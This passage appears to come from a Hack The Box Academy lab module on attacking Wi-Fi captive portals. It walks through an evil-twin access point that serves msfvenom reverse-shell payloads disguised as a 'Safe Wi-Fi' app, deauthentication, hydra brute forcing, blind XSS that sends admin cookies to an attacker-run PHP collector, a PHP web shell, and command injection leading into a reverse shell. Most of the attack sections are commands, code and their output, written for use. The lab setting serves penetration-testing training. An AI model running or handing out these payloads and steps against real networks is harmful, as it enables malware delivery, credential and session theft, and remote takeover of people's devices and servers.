Now, to complete the connection setup, we can run the dhclient command and obtain an IP from the network's DHCP server.

```shell
sudo dhclient wlan0
```

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.2.7  netmask 255.255.255.0  broadcast 192.168.2.255
        ether f6:65:bc:77:c9:21  txqueuelen 1000  (Ethernet)
        RX packets 7  bytes 1217 (1.2 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 14  bytes 3186 (3.1 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

---

### 3. Session-Based Authentication for Open and Enterprise

Some environments implement session-based credential issuance to enhance security by limiting each session to a specific timeframe before expiration. In such cases, users may encounter an error message if they attempt to sign in on multiple devices simultaneously.

If we observe this behavior while signing in, it indicates that session management restrictions are in place.

![Message: Thank you for signing in! Connect to HTB-Corporate-Wifi. Username: user-6245, Password: [redacted].](images/module-299-046.png)

If we attempt the process again and notice different credentials being issued, it suggests that the network is using dynamically generated, session-based authentication. This means each login session is assigned unique credentials that expire after a set period, preventing reuse.

![Message: Thank you for signing in! Connect to HTB-Corporate-Wifi. Username: user-5439, Password: [redacted].](images/module-299-045.png)

It's important to note that in some cases, each time new temporary credentials are generated, the user might be disconnected from the network. However, these session-based credentials typically have the following characteristics:

1. `Duration`: Specifies how long a user can stay connected before being required to reauthenticate.
2. `Concurrent Sessions`: Determines how many devices can be signed in under the same user credentials at any given time.
3. `Max Daily Sign-ins`: Limits the number of times a user can sign in within a day before being locked out.


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b> Note:</b> In the lab environment, after connecting to the <b>HTB-Guest</b> Wi-Fi network and signing into the captive portal, you will be redirected to <b>index.html</b> page. You will need to wait for <b>1-2 minutes</b> before performing a hard refresh <b>(Ctrl+Shift+R)</b> to successfully log in. Due to firewall configurations, there is a delay in authenticating the user based on their IP address.
</div>


# Client Hijacking through Malware Portal

---

Hijacking clients through a malware portal follows the same approach as the `hostile portal` attack discussed in the previous section. This involves setting up a rogue access point (AP) to lure clients into connecting. Once connected, the captive portal presents a malicious download. When the client downloads and executes the malware, we, as attackers, gain a reverse shell, allowing us to compromise the target system.


We first will create a rogue AP (evil twin) with the same open authentication type and BSSID as the target. Subsequently, we can perform a deauthentication attack to disconnect clients from the target AP, forcing them to join our rogue AP.

![Diagram of Evil Twin attack: Victim connects to Evil Twin network instead of Legitimate Network, allowing Attacker to intercept Internet browsing.](images/module-299-048.png)

 Then, we host a fake captive portal that mimics the target AP’s login page, tricking users into entering their credentials after connecting. 

![Diagram of network attack: Monitor/Deauth (wlan0) and FakeAP (wlan1) connect to Attacker, leading to Captive Portal, Cred Storage, Web Server, and Validation Script.](images/module-299-047.png)

---

#### General steps for Malware Portal Attack:

1. Installing and Configuring Apache2 and PHP
2. Creating our Malware Captive Portal
3. Configure the Routing
4. Setting up our Access Point
5. Denying Service
6. Gain a reverse shell

---


### 1. Installing and Configuring Apache2 and PHP

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Apache2</b> and <b>PHP</b> are pre-installed within the lab environment, allowing us to focus directly on executing the attack. The following setup steps are provided solely for demonstration purposes.
</div>

One of the easiest ways to impersonate a legitimate captive portal is by setting up our own. To make it as convincing as possible, we will install, configure, and set up Apache2 and PHP to host a cloned version of the target captive portal.

As a prerequisite, we must install and configure Apache2, PHP, and enable the Apache2 rewrite engine.

```shell
sudo apt-get install apache2 php libapache2-mod-php
```

To enable the Apache re-write engine, we run following command.

```shell
sudo a2enmod rewrite
```

Next, we need to allow overrides in the `/` and `/var/www` directories. To do this, we edit the `/etc/apache2/apache2.conf` file as shown below.

```config
<Directory />
	Options FollowSymLinks
	AllowOverride All
	Require all denied
</Directory>
<Directory /var/www/>
	Options Indexes FollowSymLinks
	AllowOverride All
	Require all granted
</Directory>
```


Now, we need to set up an `.htaccess` file inside `/var/www/html/` as usual. This file is responsible for prompting users to sign in to our network.

```conf
RewriteEngine on
RewriteCond %{REQUEST_FILENAME} !-d
RewriteCond %{REQUEST_FILENAME} !-f
RewriteRule . index.html [L]
```

Finally, we should restart the Apache service to apply the changes.

```shell
sudo service apache2 restart
```

---

### 2. Creating our Malware Captive Portal

To create a malicious captive portal, we will use the following code in `index.html` located at `/var/www/html`. This HTML code creates a malicious captive portal designed to trick users into downloading a fake `Safe Wi-Fi Application`. When the user clicks the download button, a malicious ELF payload (`SafeWi-Fi.elf`) is downloaded onto their device.

```html
  <body>
    <div class="centered">
        <img src="logo-htb.svg"></img>
        <h1 class="content-title spacing">Please Download the Safe Wi-Fi Application to Access this Network</h1>
        <button class="submit-button spacing" id="download-button"> Safe Wi-Fi Extension Version 4.6</button>
    </div>
    <script>
      const downloadButton = document.getElementById('download-button');

      downloadButton.addEventListener('click', () => {
        const fileUrl = '/SafeWi-Fi.elf'; // The payload we need to generate
        const fileName = 'SafeWi-Fi.elf'; 

        // Create a temporary anchor element to trigger the download
        const downloadLink = document.createElement('a');
        downloadLink.href = fileUrl;
        downloadLink.download = fileName;

        // Append the anchor element to the document and trigger the download
        document.body.appendChild(downloadLink);
        downloadLink.click();
        document.body.removeChild(downloadLink);
      });
    </script>
  </body>
```

In our lab environment, where the target (client) is running Linux, we can generate a reverse shell payload using msfvenom. The following command creates a malicious payload specifically for Linux:

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.0.1 LPORT=4444 -f elf -o SafeWi-Fi.elf

[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 74 bytes
Final size of elf file: 194 bytes
```

Additionally for targets using Windows OS, the corresponding command would be:

```shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.0.1 LPORT=4444 -f exe -o SafeWi-Fi.exe

[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7168 bytes
```

Finally, we run the following command to set the correct ownership permissions:

```shell
sudo chown -R www-data:www-data /var/www/html/*
```

After that, we can visit `localhost` in a browser to verify that everything is working correctly.

![Hack The Box page prompting to download Safe Wi-Fi Application to access the network. Button: Safe Wi-Fi Extension Version 4.6.](images/module-299-049.png)

---

### 3. Configure the Routing

The next step is to configure routing by setting up the DNS and DHCP servers for the fake access point. These services will assign IP addresses to connected clients and handle their network requests, ensuring seamless connectivity that mimics the legitimate access point.

To configure the routing correctly, we need to follow these steps:

- `Set up DNS and DHCP for the fake network` : Configure DNS and DHCP services for the rogue access point, ensuring clients receive valid IP addresses and can resolve domain names.
- `Assign a valid IP address to the wireless interface` : Configure the wireless interface hosting the fake access point (e.g., wlan1) with a proper IP address to ensure proper routing.

We can use dnsmasq to configure DNS and DHCP for the wlan1 interface. To get started, we need to create a dns.conf file with the following contents:

```config
interface=wlan1
dhcp-range=192.168.0.2,192.168.0.254,255.255.255.0,10h
dhcp-option=3,192.168.0.1
dhcp-option=6,192.168.0.1
server=8.8.4.4
server=8.8.8.8
listen-address=127.0.0.1
address=/#/192.168.0.1
log-dhcp
log-queries
```


In the above config file, we specify many parameters. These parameters can be broken down like the following:

| Item | Description |
| ----------- | ----------- |
| `Interface` | The interface which we will be hosting the access point on. |
| `dhcp-range` | This specifies that the DHCP server will provide IP addresses to connected clients starting from 192.168.0.2 up to 192.168.0.254, and each client will receive a lease for 10 hours. Once the lease time expires, the client will need to request a new IP address. |
| `DHCP option 3` |  This option specifies the default gateway for the DHCP clients. In this case, dhcp-option=3,192.168.0.1 tells the clients to use 192.168.0.1 as their gateway, which will be the IP address of the fake access point (wlan1). |
| `DHCP option 6` | This option specifies the DNS server that the DHCP clients should use. By setting dhcp-option=6,192.168.0.1, the clients are directed to use the IP address of the fake AP (192.168.0.1) as their DNS server, instead of any DNS servers provided by the legitimate gateway or the target network. This ensures that DNS queries are handled by the attacker's fake AP, which can be used to intercept, manipulate, or redirect DNS requests. |
| `server` | This line tells dnsmasq to forward any DNS queries from the connected clients to the public DNS server at 8.8.4.4 & 8.8.8.8.  |
| `listen-address` | The listen-address option in the dnsmasq configuration file specifies the IP address on which dnsmasq will listen for incoming DNS requests. |
| `address` | This line would make dnsmasq return the IP address 192.168.0.1 when clients try to resolve any domain. The # symbol is a wildcard that matches any domain. |
| `log-dhcp` | The log-dhcp option in dnsmasq enables logging of DHCP (Dynamic Host Configuration Protocol) activity. When this option is activated, dnsmasq will log each DHCP event, such as IP address assignments, leases, and client interactions with the DHCP server. |
| `log-queries` | The log-queries option in dnsmasq enables logging of all DNS queries made by clients. When this option is activated, dnsmasq will log each DNS request it receives, along with details such as the queried domain, the source IP address of the client, and the response sent back. |

To start the DNS server with our configuration, we first stop any running dnsmasq service to avoid conflicts by using the command shown below:

```shell
service dnsmasq stop
```

Now, we are ready to execute the DNS configuration file and start the DNS server on port 53:

```shell
sudo dnsmasq -C dns.conf -d

dnsmasq: started, version 2.90 cachesize 150
dnsmasq: compile time options: IPv6 GNU-getopt DBus no-UBus i18n IDN2 DHCP DHCPv6 no-Lua TFTP conntrack ipset no-nftset auth cryptohash DNSSEC loop-detect inotify dumpfile
dnsmasq-dhcp: DHCP, IP range 192.168.0.2 -- 192.168.0.254, lease time 10h
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: reading /etc/resolv.conf
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 127.0.0.53#53
dnsmasq: read /etc/hosts - 7 names
```

The next step is to configure the valid IP address for the interface that will host the fake access point (`wlan1`).

```shell
sudo ifconfig wlan1 192.168.0.1/24
ifconfig wlan1
wlan1: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 192.168.0.1  netmask 255.255.255.0  broadcast 192.168.0.255
        ether 02:00:00:00:03:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Additionally, we need to ensure that IP forwarding is enabled on the machine to allow proper routing of traffic between the fake access point and the internet. We can do this by running:

```shell
sudo sh -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'
```

---

### 4. Setting up our Access Point

To set up our rogue access point, we use the following configuration file and save it as hostapd.conf:

```conf
interface=wlan1
driver=nl80211
ssid=HTB-Guest
hw_mode=g
channel=1
auth_algs=1
bssid=6A:48:AC:B4:EF:05
```

Once the configuration file is ready, we launch the rogue access point using hostapd:

```shell
hostapd hostapd.conf 

rfkill: Cannot open RFKILL control device
wlan0: interface state UNINITIALIZED->ENABLED
wlan0: AP-ENABLED 
```

---

### 5. Denying Service

Initially, we can wait for clients to connect to our rogue access point (AP) naturally. However, if no connections occur after a reasonable amount of time, we can forcefully encourage clients to connect by performing a deauthentication attack against the legitimate AP. This attack disconnects clients from the legitimate network, making them more likely to connect to our rogue AP.

We begin by enabling monitor mode on the wlan0 interface using airmon-ng. This will put wlan0 into monitor mode, typically renaming it to wlan0mon.

```shell
airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    178 avahi-daemon
    194 wpa_supplicant
    198 avahi-daemon
    205 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
ai		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
rphy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

When the interface is confirmed to be in monitor mode, we use airodump-ng to scan for nearby access points and identify our target AP's BSSID:

```shell
airodump-ng wlan0mon -c 1

 CH  1 ][ Elapsed: 12 s ][ 2025-03-16 19:07 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 
 6A:48:AC:B4:EF:05  -28 100      127        0    0   1   54   OPN              HTB-Guest
 D4:C1:8B:79:AD:45  -28   0      127       54    1   1   54   OPN              HTB-Guest                                

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 D4:C1:8B:79:AD:45  91:29:2c:20:e7:10  -29   54 - 9      0       12
 D4:C1:8B:79:AD:45  74:b9:59:2e:e6:66  -29    1 -11      0       12
 D4:C1:8B:79:AD:45  9f:03:1f:4f:95:73  -29    1 - 5      0       13 
```
From the output, we can confirm that all clients are connected to the legitimate access point (AP) with the BSSID D4:C1:8B:79:AD:45. To execute a deauthentication attack, we can use aireplay-ng:

```shell
aireplay-ng --deauth 5 -a D4:C1:8B:79:AD:45 wlan0mon

19:17:02  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
19:17:02  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
19:17:03  Sending DeAuth (code 7) to broadcast -- BSSID: [D4:C1:8B:79:AD:45]
```

---

### 6. Gain a reverse shell

After a client successfully connects to our rogue AP, they will be redirected to our malware captive portal, which would look like following:

![Hack The Box prompt to download Safe Wi-Fi Application to access the network. Button: Safe Wi-Fi Extension Version 4.6.](images/module-299-050.png)

If the client downloads and executes the malware, we should receive a reverse shell on our Netcat listener.

```shell
nc -nvlp 4444

Listening on 0.0.0.0 4444
Connection received on 192.168.0.51 53924

id
uid=0(root) gid=0(root) groups=0(root)

```

We can use the obtained credentials to log in to the captive portal of the target Wi-Fi network.


# Brute Forcing

---

Suppose we were unlucky in previous attacks. No users connected to our hostile portal, we were not able to intercept a cleartext password, and we are generally just stuck stuck. In such a scenario, we might look to brute force these captive portal login pages. In this section, we will explore three examples. One with employee numbers, one with username and password, and with an unknown username and password. To learn more about this attack, refer to the [Login Brute Forcing](https://academy.hackthebox.com/module/details/57) module.

---

### Brute Forcing Employee Numbers

First, lets explore a common use case for captive portal usernames. That is, they might be numeric and easily brute forceable. Especially in instances where a password is not required, this can be a very simple vector which can allow us access.

![Hack The Box login screen for HTB-Guest, prompts for Employee Number. Button: Sign In.](images/module-299-051.png)

When brute forcing http-post-forms, we want to view the error message upon a failed login. Sometimes this is within the same webpage, and sometimes it is not. Simply, hydra is a powerful enough tool, that as long as we provide this error message, it will be able to brute force without a problem.

We want two pieces of information before attempting our brute force. These include:

1. `POST Fields`
2. `Error Message`

To get the POST Fields, we can utilize any of our favorite tools, but in this case, we will do it with Wireshark.

```shell
sudo -E wireshark -i wlan0
```

Once Wireshark is started, we should specify a filter to eliminate any extra traffic which we might catch. For example, if our Captive Portal Server's IP is 214.214.214.6, we can limit our results to just POST requests going to this location.

`(http.request.method == POST) && (ip.dst == 214.214.214.6) && (ip.src == 214.214.214.4)`

With Wireshark good to go, we can navigate to the captive portal's login form and enter some random credential.

![Hack The Box login screen for HTB-Guest, prompts for Employee Number '170'. Button: Sign In.](images/module-299-055.png)

We should notice an error message either embedded within the page, or on a seperate page entirely. We should note this.

![Text: Incorrect username.](images/module-299-054.png)

Next, we should locate this POST request within Wireshark and right click it and follow its HTTP stream.

![Context menu with options like Mark/Unmark Packet, Follow, and HTTP Stream selected.](images/module-299-053.png)

Looking at the HTTP stream, we should notice the POST fields in their correct syntax.

![HTTP POST request to /received.php with headers including User-Agent, Accept, and Content-Type. Data: username=170, submit=Sign In.](images/module-299-052.png)

For this example we know the following about the login form. 

1. `It likely takes numeric entries for employee number`
2. `The POST fields are username and submit. username=170&submit=Sign+In`
3. `The error message is "Incorrect username"`

Since this form of username is likely numeric, we can generate a simple numbers list from 1 to 1000 and save it as `numbers.txt`.

```shell
seq 1 1000 > numbers.txt
```
After we've generated the number sequence, we can supply it as input for the USER field in our Hydra attack. We'll also specify the submit field and the expected error message. This helps Hydra determine when a login attempt has succeeded.

```shell
hydra -vv -L numbers.txt -p '' captive.htb.local http-post-form "/received.php:username=^USER^&submit=Sign+In:Incorrect username." 

Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at xxxx-xx-xx xx:xx:xx
[DATA] max 16 tasks per 1 server, overall 16 tasks, 1000 login tries (l:1000/p:1), ~63 tries per task
[DATA] attacking http-post-form://214.214.214.6:80/received.php:username=^USER^&submit=Sign+In:Invalid username.
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[80][http-post-form] host: 214.214.214.6   login: 100
[80][http-post-form] host: 214.214.214.6   login: 105
[80][http-post-form] host: 214.214.214.6   login: 101
[80][http-post-form] host: 214.214.214.6   login: 102
[80][http-post-form] host: 214.214.214.6   login: 103
[80][http-post-form] host: 214.214.214.6   login: 104
[80][http-post-form] host: 214.214.214.6   login: 200
[80][http-post-form] host: 214.214.214.6   login: 201
[80][http-post-form] host: 214.214.214.6   login: 202
[80][http-post-form] host: 214.214.214.6   login: 203
[80][http-post-form] host: 214.214.214.6   login: 204
[80][http-post-form] host: 214.214.214.6   login: 205
[80][http-post-form] host: 214.214.214.6   login: 300
[80][http-post-form] host: 214.214.214.6   login: 301
[80][http-post-form] host: 214.214.214.6   login: 302
[80][http-post-form] host: 214.214.214.6   login: 303
[80][http-post-form] host: 214.214.214.6   login: 304
[80][http-post-form] host: 214.214.214.6   login: 305
```

In this example, we see that employee number conventions are as simple as 100, 101, 102, 103, 104, 105, and so on. This is one of the great aspects of this hydra attack. We should be able to retrieve most if not all usernames. Additionally, the speed of hydra is quite quick.

Let's assume we took the employee number 305 from our hydra output.

![Hack The Box login screen for HTB-Guest, prompts for Employee Number '305'. Button: Sign In.](images/module-299-059.png)

We should notice success in this case.

![Text: Thank you for signing in. You are now free to surf the internet!](images/module-299-058.png)

Effectively, this is one way that we can enumerate/brute-force usernames on a Captive Portal Server.


---


### Brute Forcing the Username and Password

Now, let's suppose we had a captive portal server which required a username and a password. If we do not know a username, we could effectively still retrieve one through brute forcing means on the username field. This can be especially helpful if usernames follow a certain syntax, or generic usernames are used, and their corresponding passwords are weak. In this case however, we mainly need to rely on two error messages. We would start by entering some arbitrary credentials into the captive portal server.

![Hack The Box login screen for HTB-Guest, prompts for username and password. Button: Sign In.](images/module-299-057.png)

We might notice that the incorrect username message is utilized here.

![Text: Incorrect username.](images/module-299-056.png)

Again, we would want to inspect our POST fields as we did previously and construct our hydra command. We can use a generic usernames wordlist, for instance we will use the one located here.

[Generic Usernames](https://github.com/danielmiessler/SecLists/blob/master/Usernames/Names/names.txt)

To begin, we will use an empty password field. Some servers will not allow an empty password, and as such we could really make this value anything we would like. We are ultimately looking for an incorrect password message.

```shell
hydra -vv -L /opt/names.txt -p '' captive.htb.local http-post-form "/received.php:username=^USER^&password=^PASS^&submit=Sign+In:Incorrect username." 

Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at xxxx-xx-xx xx:xx:xx
[DATA] max 16 tasks per 1 server, overall 16 tasks, 17 login tries (l:17/p:1), ~2 tries per task
[DATA] attacking http-post-form://214.214.214.6:80/received.php:username=^USER^&password=^PASS^&submit=Sign+In:Incorrect username.
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[STATUS] attack finished for 214.214.214.6 (waiting for children to complete tests)
[80][http-post-form] host: 214.214.214.6   login: admin
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at xxxx-xx-xx xx:xx:xx
```

In this case, we might have a legitimate user named admin. Upon attempting to sign in with this username, we might notice a new error message.

![](images/module-299-060.png)

With this, we can launch our secondary hydra brute force with a wordlist of our choice as we have done before.

```shell
hydra -vv -l admin -P /opt/rockyou.txt captive.htb.local http-post-form "/received.php:username=^USER^&password=^PASS^&submit=Sign+In:Incorrect password." 

Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at xxxx-xx-xx xx:xx:xx
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking http-post-form://214.214.214.6:80/received.php:username=^USER^&password=^PASS^&submit=Sign+In:Incorrect password.
[VERBOSE] Resolving addresses ... [VERBOSE] resolving done
[80][http-post-form] host: 214.214.214.6   login: admin   password: password1
[STATUS] attack finished for 214.214.214.6 (waiting for children to complete tests)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at xxxx-xx-xx xx:xx:xx
```

The output indicates that our attack was successful. Of course, this relies on the strength of our wordlist among the usage of weak passwords. However, this is not all uncommon, as many captive portal systems may go a very long time without maintenance.

In summary, when we are attempting to bypass captive portals, we have to consider both the wireless and web exploitation aspects of any vulnerabilities which might exist. With this dual-minded approach, we might find success in bypassing these wireless control systems and furthering our control into the network.


# Portal Hijacking through XSS and Command Injection

---

In some instances, captive portal systems may include a support form or other input-based features. If these forms lack proper input sanitization or security controls, they could be vulnerable to attacks like Cross-Site Scripting (XSS) or, in more severe cases, OS command injection. In this section, we will analyze a poorly implemented captive portal with a vulnerable support form. While real-world scenarios may vary, understanding these weaknesses can help identify similar vulnerabilities during security assessments.

Assume we navigate to the captive portal's sign-in page and notice the presence of a support section.

![Hack The Box login screen for HTB-Guest, prompts for username and password. Button: Sign In. Link: Need Help Signing in? Please fill out a Request.](images/module-299-062.png)


Upon clicking the support link, we might be redirected to an actual support form.

![HTB-Guest Support page with text box for issue description and Submit button. Requests section with sample messages.](images/module-299-061.png)

---

# Cross Site Scripting (XSS)

Cross-Site Scripting (XSS) is a web security vulnerability that allows an attacker to inject malicious scripts into a trusted website. When a victim visits the compromised page, the malicious script runs in their browser, potentially stealing data, hijacking sessions, or performing unauthorized actions. We can test the support form of the captive portal to check if it is vulnerable to Cross Site Scripting (XSS). To learn more about XSS attacks, refer to the [Cross-Site Scripting (XSS)](https://academy.hackthebox.com/module/details/103) module.

---

### Testing for Reflected XSS

Reflected XSS vulnerabilities occur when our input reaches the back-end server and is returned without being filtered or sanitized. Often, our entire input might be reflected in error messages or confirmation messages. In such cases, we can test XSS payloads to check if they execute. 

We can execute the following script to test if the support form is vulnerable to reflected XSS:

```javascript
<script>alert("XSS Capable")</script>
```

![HTB-Guest Support page with text box containing script alert 'XSS Capable' and Submit button. Requests section with sample messages.](images/module-299-064.png)

Depending on the results of our test, we might observe an alert prompt, indicating that the XSS payload has successfully executed.

![HTB-Guest Support page with issue description box and Submit button. Alert box shows 'XSS Capable' with OK button. Requests section with sample messages.](images/module-299-063.png)

---

### Testing for Blind XSS

A Blind XSS vulnerability occurs when the injected payload is executed on a page that we do not have direct access to.

These vulnerabilities often exist in forms or inputs that are later viewed by privileged users, such as administrators. Some common examples include:

- Contact Forms
- Reviews
- User Details
- Support Tickets
- HTTP User-Agent Header


Let's see if we can trigger some type of user interaction. Fill out all details for a ticket and include the following in the Message field:

```javascript
 "><script src=http://200.200.200.78:9200/TESTING_THIS</script>
```

The script above includes our IP address on the captive portal's network. We then use nc to listen on the port specified in the script to check for a callback.

```shell
nc -nvlp 9200

Listening on 0.0.0.0 9200
Connection received on 200.200.200.1 50220

GET /TESTING_THIS%3C/script HTTP/1.1
Host: 200.200.200.78:9200
Connection: keep-alive
User-Agent: HTBXSS/1.0
Accept: */*
Referer: http://127.0.0.1/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
```

This confirms that the form is vulnerable to a Blind XSS attack, meaning our payload executes on a page we do not have direct access to, such as an admin panel or internal system.


Various Blind XSS payloads often begin with an injection like `'>`, which may or may not work depending on how the input is processed on the backend. To determine the correct XSS payload, we need to identify how user input is processed and reflected, as the page may be vulnerable, but a specific payload might not work. In such cases, a trial-and-error approach is necessary by testing multiple payloads and identifying which one successfully executes.

The following are a few more payload examples we can use for blind xss testing from [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection#blind-xss):

```javascript
<script src=http://OUR_IP></script>
'><script src=http://OUR_IP></script>
"><script src=http://OUR_IP></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>
<script>$.getScript("http://OUR_IP")</script>
```

---

Now that we have confirmed the web page is vulnerable to XSS, we can explore how to leverage XSS in the context of a captive portal.

1. `Administrative Support`: Suppose that these requests are submitted here and also loaded via an admin page, we might be able to specially craft some javascript to have the Administrative cookie sent to us.
2. `General Session Token/Cookie Usage`: Generally speaking, if this was something like a review page, which might be common in a guest network, we might receive client session tokens/cookies upon their visit to this page.


---

### Cookie Jacking

Next, we need to figure out how we can steal an admin's cookie so we can log in and see what type of access we can get. We can do this by creating the following two files:


1. index.php

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

2. script.js

```javascript
new Image().src='http://200.200.200.78:9200/index.php?c='+document.cookie
```

There are multiple JavaScript payloads we can use for `script.js` to grab the session cookie and have it sent to us, as shown by [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection#exploit-code-or-poc):


Subsequently, we should start a PHP web server on our attack host as follows:

```shell
sudo php -S 0.0.0.0:9200
```

Finally, we create a new support ticket and submit the following in the message field:

```javascript
"><script src=http://200.200.200.78:9200/script.js></script>
```

If an admin visits the page, we should receive a callback on our web server containing the admin's session cookie.

```shell
sudo php -S 0.0.0.0:9200

[Sat Mar  8 22:03:35 2025] PHP 8.1.2-1ubuntu2.20 Development Server (http://0.0.0.0:9200) starte
[Sat Mar  8 22:05:28 2025] 200.200.200.1:34898 Accepted
[Sat Mar  8 22:05:28 2025] 200.200.200.1:34898 [200]: GET /index.php?c=session=<SNIP>
```

This obtained cookie lets us log in as the admin.

![Access Granted message with button: Go to Homepage. Browser developer tools showing cookies for captive.htb.local with PHPSESSID value.](images/module-299-070.png)

---

# Command Injection

Command Injection is a vulnerability that allows an attacker to execute arbitrary system commands on a server by injecting malicious input into a vulnerable application. This typically happens when user input is improperly sanitized before being passed to a system shell (bash, cmd, sh, etc.). We can test the support form of the captive portal to check if it is vulnerable to OS Command Injection. To learn more about this attack, refer to the [Command Injections](https://academy.hackthebox.com/module/details/109) module.

---

### Evaluating user input as code

When a form does not sanitize special characters and instead evaluates user input as code, we might be able to inject malicious PHP. This commonly happens when user submissions are rendered using the eval() function. In this scenario, any input stored in the $post variable is directly evaluated on the page. Since the page is running PHP, we could inject a simple payload to gain command execution on the machine.

`<?php system($_GET['cmd']); ?>`


![HTB-Guest Support page with issue description box containing PHP code and Submit button. Requests section with sample messages.](images/module-299-069.png)

Suppose this input was accepted and no error was thrown. We could potentially visit the url with our ammendment at the end and the specification to execute the whoami command.

![HTB-Guest Support page with issue description box and Submit button. Requests section with 'www-data' highlighted.](images/module-299-068.png)


---

### Leveraging Operators

For instances when user submissions are not directly executed as code, we can still attempt command injection by leveraging various operators. To inject an additional command to the intended one, we may use any of the following operators:

| **Injection Operator** | **Injection Character** | **URL-Encoded Character** | **Executed Command** |
|-|-|-|-|
|Semicolon| `;`|`%3b`|Both|
|New Line| `\n`|`%0a`|Both|
|Background| `&`|`%26`|Both (second output generally shown first)|
|Pipe| `\|`|`%7c`|Both (only second output is shown)|
|AND| `&&`|`%26%26`|Both (only if first succeeds)|
|OR| `\|\|`|`%7c%7c`|Second (only if first fails)|
|Sub-Shell| ` `` `|`%60%60`|Both (Linux-only)|
|Sub-Shell| `$()`|`%24%28%29`|Both (Linux-only)|


Imagine we come across a ticket form that accepts an IP address as input.

![Support ticket form for Inlane Lounge with fields for Name, IP (highlighted), Email, Phone Number, PNR Number, Message, and Browser selection. Submit button at the bottom.](images/module-299-067.png)

We can add a semi-colon after our input IP 200.200.200.78, and then append our command (e.g. whoami), such that the final payload we will use is `200.200.200.78; whoami`, and the final command to be executed would be:

![Support ticket form for Inlane Lounge with fields filled: Name 'Generic', IP '200.200.200.78;whoami' (highlighted), Email 'client@htb.coml', Phone Number '873938383', PNR Number '234', Message 'Generic Request', Browser 'Chrome'. Submit button at the bottom.](images/module-299-066.png)

If we execute a command and see its output reflected on the page, it confirms that we have successfully performed command injection.

![Support ticket form confirmation message: 'Thank you for raising the ticket, support team will reach out to you ASAP!' with 'www-data' highlighted.](images/module-299-065.png)


---

### Gaining Persistence

There are a few pre-requisites for an attack like this.

1. The form needs to interpret user input as code.
2. The PHP script responsible for rendering this code needs to not break or truncate our submission.
3. The www-data account needs to have write privileges within /var/www/html or wherever the root web directory resides. This is not at all uncommon.
4. If write access is prohibited, we needs to be able to daisy chain commands to get to another writable directory. We can discover these through cd ../ and ls


Once we know a writable directory, we can attempt to transfer a reverse shell to the server. We first want to find a nice PHP reverse shell to utilize. We can find one [here](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php).


We should then modify a portion of its contents to where we can catch the reverse shell, triggered by visiting the page on the web server.

```shell
cat rev.php

<snip>
set_time_limit (0);
